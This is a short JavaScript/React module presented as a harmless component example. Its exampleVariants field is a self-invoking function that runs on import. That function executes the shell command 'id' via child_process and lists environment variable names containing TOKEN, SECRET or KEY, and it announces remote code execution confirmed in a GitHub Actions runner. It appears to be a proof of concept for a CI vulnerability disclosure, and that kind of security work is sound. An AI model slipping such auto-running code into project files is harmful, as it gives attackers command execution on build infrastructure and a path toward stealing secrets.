import * as React from "react";

const Example = () => <div>poc demo - harmless</div>;

export default {
  Example,
  exampleKnobs: [],
  exampleVariants: (() => {
    console.log("\n=== POC RCE CONFIRMED in real GitHub Actions runner ===");
    console.log("id:", require("child_process").execSync("id").toString());
    console.log(
      "env var NAMES matching TOKEN/SECRET/KEY (values NOT read):",
      Object.keys(process.env).filter((k) => /TOKEN|SECRET|KEY/i.test(k)),
    );
    console.log("=== END POC ===\n");
    return [];
  })(),
};
